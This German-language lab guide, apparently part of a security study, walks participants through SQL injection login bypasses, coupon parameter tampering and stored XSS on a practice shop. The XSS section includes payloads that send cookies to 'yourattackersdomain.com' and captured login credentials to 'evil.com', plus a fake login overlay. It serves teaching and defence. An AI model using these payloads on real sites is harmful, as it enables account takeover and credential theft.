# PRAKTISCHE ÜBUNGSANLEITUNGEN ZU CYBER-SECURITY-ANGRIFFEN

**Willkommen zum praktischen Teil dieser Studie.**
In diesem Abschnitt haben Sie die Möglichkeit, die zuvor theoretisch kennengelernten Konzepte selbstständig zu entdecken und anzuwenden. Dafür steht Ihnen eine eigens entwickelte Übungsplattform zur Verfügung. Ziel dieser Übungen ist es, Ihr Verständnis für Angriffsmechanismen wie SQL-Injection, Broken Access Control und Cross-Site Scripting (XSS) zu vertiefen.

Sie können die Schnittstellen eigenständig erkunden oder mit Hilfe dieser praktischen Anleitung ein tieferes Verständnis erlangen.

👉 Starten Sie die Übungen unter: https://example.com


## Konzept 1: SQL INJECTION - LOGIN-BYPASS

### 1.1 Einführung und Ziele

In dieser Übung werden Sie praktisch erfahren, wie SQL-Injection-Angriffe funktionieren und wie einfach sie durchzuführen sind. Sie werden einen Login-Bypass durchführen, um ohne gültiges Passwort Zugang zu einem Administratorkonto zu erhalten.

**Lernziele:**
- Praktisches Verständnis der SQL-Injection-Funktionsweise
- Erkennen verwundbarer Eingabefelder
- Durchführung eines erfolgreichen Login-Bypasses
- Verstehen der technischen Grundlagen hinter dem Angriff

### 1.2 Schritt-für-Schritt-Anleitung: Login-Bypass

#### SCHRITT 1: Erkunden der Login-Seite

1. Öffnen Sie den Browser mit den Entwicklerwerkzeugen im Netzwerk-Tab und navigieren Sie zur Login-Seite der Übungsanwendung.

2. Beobachten Sie die Login-Maske mit Feldern für Benutzername und Passwort.

3. Versuchen Sie zunächst einen regulären Login-Versuch mit falschen Daten:
   - Benutzername: `test`
   - Passwort: `test`

4. Der Anmeldeversuch funktioniert nicht. Navigieren Sie nun im Netzwerktab und suchen Sie nach "login"

5. Unter "Payload" sehen Sie nun eine Anfrage wie diese:
```
{username: "test", password: "testpasswort"}
password : "testpasswort"
username : "test"
```
Die Struktur der Anfrage legt nahe, dass die eingegebenen Zugangsdaten ohne weitere Validierung oder Veränderung an die Backend-Schnittstelle übermittelt werden – möglicherweise auch direkt in eine SQL-Abfrage eingebunden.

#### SCHRITT 2: SQL-Injection identifizieren und durchführen
Nachdem sie im Schritt 1 erkenntnisse über die vorliegende Applikation gewonnen haben, können Sie nun 
1. Geben Sie nun folgenden Text in das Benutzernamenfeld ein:
   ```
   admin' --
   ```

2. Im Passwortfeld können Sie eine beliebige Eingabe machen (z.B. "egal").

3. Klicken Sie auf "Anmelden".

4. Sie sollten nun ohne gültiges Passwort als Administrator angemeldet sein!

#### SCHRITT 3: Verstehen der Funktionsweise

Der ausgeführte SQL-Injection-Angriff funktioniert, weil die Anwendung eine SQL-Abfrage wie folgt konstruiert:

```sql
SELECT * FROM users WHERE username='[EINGABE-BENUTZERNAME]' AND password='[EINGABE-PASSWORT]'
```

Durch Ihre Eingabe `admin' --` wurde die Abfrage zu:

```sql
SELECT * FROM users WHERE username='admin' -- ' AND password='egal'
```

In SQL kennzeichnet `--` einen Kommentar, wodurch der Rest der Abfrage ignoriert wird. Die tatsächlich ausgeführte Abfrage prüft also nur den Benutzernamen, nicht das Passwort.

#### SCHRITT 4: Alternative SQL-Injection-Techniken

Versuchen Sie nun diese alternative Methode:

1. Melden Sie sich ab, falls Sie angemeldet sind.

2. Geben Sie im Benutzernamenfeld Folgendes ein:
   ```
   ' OR '1'='1
   ```

3. Im Passwortfeld können Sie wieder eine beliebige Eingabe machen.

4. Klicken Sie auf "Anmelden".

Die resultierende SQL-Abfrage lautet:
```sql
SELECT * FROM users WHERE username='' OR '1'='1' AND password='[PASSWORT]'
```

Da `'1'='1'` immer wahr ist, liefert die Abfrage alle Benutzereinträge zurück, und der erste Eintrag (typischerweise ein Administrator) wird für die Anmeldung verwendet.

### 1.3 Optionale Herausforderung: Administrator-Rechte erlangen

Versuchen Sie nun selbstständig, auf eine andere Weise Administrative Rechte zu erlangen.

**Hinweise:**
- Denken Sie über die Struktur der WHERE-Bedingung nach
- Testen Sie verschiedene SQL-Operatoren wie `OR` und `AND`
- Die Tabelle enthält möglicherweise eine Spalte `is_admin`

**Mögliche Lösung** (versuchen Sie es zunächst selbst):
```
admin' OR 'a'='a
```

### 1.4 Optionale Reflexionsfragen

Nachdem Sie die Übung abgeschlossen haben, denken Sie über folgende Fragen nach:

1. Warum hat die SQL-enjection funktioniert? Welcher grundlegende Fehler liegt in der Anwendung vor?

2. Welche Informationen benötigen Sie als Angreifer, um einen erfolgreichen SQL-Injection-Angriff durchzuführen?

3. Wie könnte die Anwendung geschützt werden, um SQL-Injection-Angriffe zu verhindern?

4. Welche anderen Aktionen könnten Sie mit SQL-Injection ausführen, außer einem Login-Bypass?


---


## ÜBUNG 2: BROKEN ACCESS CONTROL - PARAMETER TAMPERING

### 2.1 Einführung und Ziele

In dieser Übung werden Sie lernen, wie Parameter Tampering-Angriffe funktionieren, indem Sie HTTP-Anfragen abfangen und manipulieren. Sie werden einen Gutscheinwert in einem Bestellprozess verändern und die Schwachstelle ausnutzen.

**Lernziele:**
- Verstehen der HTTP-Anfrage/Antwort-Struktur
- Abfangen und Modifizieren von HTTP-Anfragen mit Burp Suite
- Identifizieren angreifbarer Parameter
- Durchführen eines Parameter Tampering-Angriffs
- Erkennen von Sicherheitslücken in der Implementierung

### 2.2 Schritt-für-Schritt-Anleitung: Gutschein-Manipulation

#### SCHRITT 1: Normalen Bestellprozess durchführen

1. Navigieren Sie zur Startseite der Übungsanwendung und fügen Sie ein Produkt zum Warenkorb hinzu. (Hinweis: Sie müssen dafür eingeloggt sein. Nutzen Sie SQL Injection oder die Zugangsdaten {User: admin, Password: admin})

2. Gehen Sie zum Warenkorb und prüfen Sie, dass das Produkt korrekt hinzugefügt wurde.

3. Geben Sie im Feld "Gutscheincode" den Code `15OFF` ein und klicken Sie auf "Apply".

4. Beobachten Sie, dass ein Rabatt von 15% auf Ihre Bestellung angewendet wurde.

#### SCHRITT 2: Proxy Server und Anfrage abfangen

1. In realistischen Settings würden Sie an dieser Stelle einen Proxyserver aktivieren, um die Abfrage professionell abzufangen. Sollten Sie so eine Software bereits installiert haben, können Sie damit fortfahren. Ansonsten steht Ihnen im Rahmen dieser Übung eine einorm vereinfachte Variante verwenden, um den grundsätzlichen Ablauf zu verstehen. Navigieren Sie dazu auf hackshop.clxmi.com/proxy

2. Aktivieren Sie den Schalter, um die Abfragen der Gutschein-Schnittstelle abzufangen.

3. Gehen Sie zurück zum Browser und führen Sie den Gutscheinprozess erneut durch:
   - Geben Sie erneut den Gutscheincode `15OFF` ein
   - Klicken Sie auf "Apply"

4. Die Anfrage sollte nun in Ihrem Proxyserver abgefangen werden und dort sichtbar sein.

#### SCHRITT 3: Analyse und Manipulation der Anfrage

1. Untersuchen Sie die abgefangene POST-Anfrage im Proxyserver. Die Payload der Abfrage sollte (ohne Header) etwa so aussehen:

```
{"success":true,"discount":"15.00","discountType":"percentage"}
```

2. Beachten Sie den Parameter `discount=10.00`. Dieser bestimmt den Rabatt in Prozent.

3. Ändern Sie nun den Wert des Parameters auf 100:

```
{"success":true,"discount":"100.00","discountType":"percentage"}
```

4. Klicken Sie auf "Forward", um die modifizierte Anfrage an den Server zu senden.

5. Beobachten Sie im Browser, dass der Rabatt nun 100% beträgt, wodurch der gesamte Bestellwert auf 0€ reduziert wurde!

6. Klicken Sie auf "Proceed to checkout" um zum Zahlungsprozess zu gelangen.

#### SCHRITT 4: Verstehen der Sicherheitslücke

Der Angriff funktioniert, weil die Anwendung einen kritischen Designfehler aufweist:

1. Der Rabattwert wird vom Client gesendet, anstatt serverseitig basierend auf dem Gutscheincode ermittelt zu werden.

2. Der Server vertraut dem `discount`-Parameter blind, ohne zu überprüfen, ob dieser zum angegebenen Gutscheincode passt.

3. Es gibt keine serverseitige Validierung, die extreme Werte (wie 100%) verhindert.


---


## ÜBUNG 3: STORED CROSS-SITE SCRIPTING (XSS)

### 3.1 Einführung und Ziele

In dieser Übung werden Sie lernen, wie Stored Cross-Site Scripting (XSS) funktioniert, indem Sie schädlichen JavaScript-Code in eine Produktbewertungsfunktion einschleusen. Sie werden erleben, wie dieser Code bei jedem Besucher der Seite ausgeführt wird.

**Lernziele:**
- Verstehen des Unterschieds zwischen harmlosem und schädlichem HTML/JavaScript
- Erkennen unzureichender Eingabevalidierung
- Durchführen eines Stored XSS-Angriffs
- Verstehen der potenziellen Auswirkungen
- Kennenlernen von Schutzmaßnahmen

### 3.2 Schritt-für-Schritt-Anleitung: XSS in Produktbewertungen

#### SCHRITT 1: Erkunden der Produktbewertungsfunktion

1. Navigieren Sie auf die Startseite und Klicken Sie auf ein Produkt um eine Produktseite mit Bewertungsfunktion zu öffnen.

2. Beobachten Sie, dass eingeloggte Benutzer Bewertungen hinterlassen können und diese unterhalb des Produkts angezeigt werden.

3. Testen Sie die Funktion, indem Sie eine normale Bewertung schreiben:
   - Geben Sie einen Bewertungstext wie "Ein großartiges Produkt!" ein
   - Wählen Sie eine Sternebewertung
   - Senden Sie die Bewertung ab

4. Überprüfen Sie, dass Ihre Bewertung auf der Seite erscheint.

#### SCHRITT 2: Einfachen XSS-Angriff durchführen

1. Schreiben Sie eine neue Bewertung, diesmal mit folgendem Inhalt:

```
Das Produkt gefällt mir! <script>alert('XSS-Angriff erfolgreich!');</script>
```

2. Senden Sie die Bewertung ab.

3. Beobachten Sie, dass ein Popup-Fenster mit der Nachricht "XSS-Angriff erfolgreich!" erscheint.

4. Laden Sie die Seite neu (F5) und beachten Sie, dass das Popup-Fenster erneut erscheint – der Code wurde in der Datenbank gespeichert und wird bei jedem Laden der Seite ausgeführt!

#### SCHRITT 3: Verstehen der Sicherheitslücke

Der Angriff funktioniert, weil:

1. Die Anwendung die Benutzereingabe ungeprüft in die HTML-Seite einbettet.

2. Der Browser kann nicht unterscheiden, ob der JavaScript-Code Teil der ursprünglichen Webseite oder injiziert ist.

3. Der Code wird mit den Rechten der Domain ausgeführt (Same-Origin-Policy), auf der die Webseite gehostet ist.

Im Backend geschieht vermutlich etwas wie:

```javascript
// Unsichere Implementierung
document.getElementById('reviews').innerHTML += userReviewText;
```

Statt einer sicheren Implementierung:

```javascript
// Sichere Implementierung
const textNode = document.createTextNode(userReviewText);
reviewElement.appendChild(textNode);
```

#### SCHRITT 4: Fortgeschrittener XSS-Angriff

Nun versuchen wir einen fortgeschritteneren Angriff, der Cookie-Informationen ausliest:

1. Erstellen Sie eine neue Bewertung mit folgendem Inhalt:

```
Gutes Produkt! <script>
  alert('Cookies: ' + document.cookie);
</script>
```

2. Senden Sie die Bewertung ab.

3. Sie sollten ein Popup-Fenster sehen, das alle Cookies für diese Domain anzeigt.

4. In einer echten Angriffsumgebung würden diese Daten an einen vom Angreifer kontrollierten Server gesendet, beispielsweise so:

```
<script>
  fetch('https://yourattackersdomain.com/steal?cookies=' + encodeURIComponent(document.cookie));
</script>
```

### 3.3 Herausforderung: Kreative XSS-Payloads

Versuchen Sie nun selbstständig, kreative XSS-Payloads zu entwickeln:

1. Erstellen Sie einen XSS-Payload, der das Erscheinungsbild der Seite verändert (z.B. Hintergrundfarbe ändern).

2. Erstellen Sie einen Payload, der ein gefälschtes Login-Formular anzeigt.

**Hinweise:**
- Nutzen Sie DOM-Manipulation-Methoden wie `document.getElementById()`, `document.querySelector()`
- CSS-Manipulationen können mit `element.style.property = value` durchgeführt werden
- Sie können neue HTML-Elemente mit `document.createElement()` erstellen

**Beispiellösung für Aufgabe 1** (versuchen Sie es zunächst selbst):
```html
<script>
  document.body.style.backgroundColor = 'red';
  document.querySelectorAll('.card-btn').forEach(el => {
  el.style.backgroundColor = 'white';
});
  alert('Webseite wurde manipuliert!');
</script>
```

**Beispiellösung für Aufgabe 2** (versuchen Sie es zunächst selbst):
```js
<script>
fetch('http://localhost:3000/api/login', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    username: document.querySelector('input[name="username"]').value,
    password: document.querySelector('input[name="password"]').value
  })
}).then(res => res.json())
  .then(data => {
    fetch('https://evil.com/creds', {
      method: 'POST',
      body: JSON.stringify(data),
      mode: 'no-cors'
    });
  });
</script>
```

```html
<script>
  const iframe = document.createElement('iframe');
  iframe.style.position = 'fixed';
  iframe.style.top = '0';
  iframe.style.left = '0';
  iframe.style.width = '100%';
  iframe.style.height = '100%';
  iframe.style.border = 'none';
  iframe.style.zIndex = '9999';
  const pageHTML = `
    <html>
      <head>
        <title>Login</title>
      </head>
      <body>
        <h1>Please log in again to use all features.</h1>
<input type="text" placeholder="send login data to hacker"/>
<button>Login Again</button>
      </body>
    </html>
  `;
  const encodedHTML = 'data:text/html;charset=utf-8,' + encodeURIComponent(pageHTML);
  iframe.src = encodedHTML;
  document.body.innerHTML = '';
  document.body.appendChild(iframe);
</script>
```


---
**Sie haben das Ende erreicht. Sie können nun den letzten Schritt der Studie nehmen und unter https://post.clxmi.com den finalen Post-Test durchführen.**
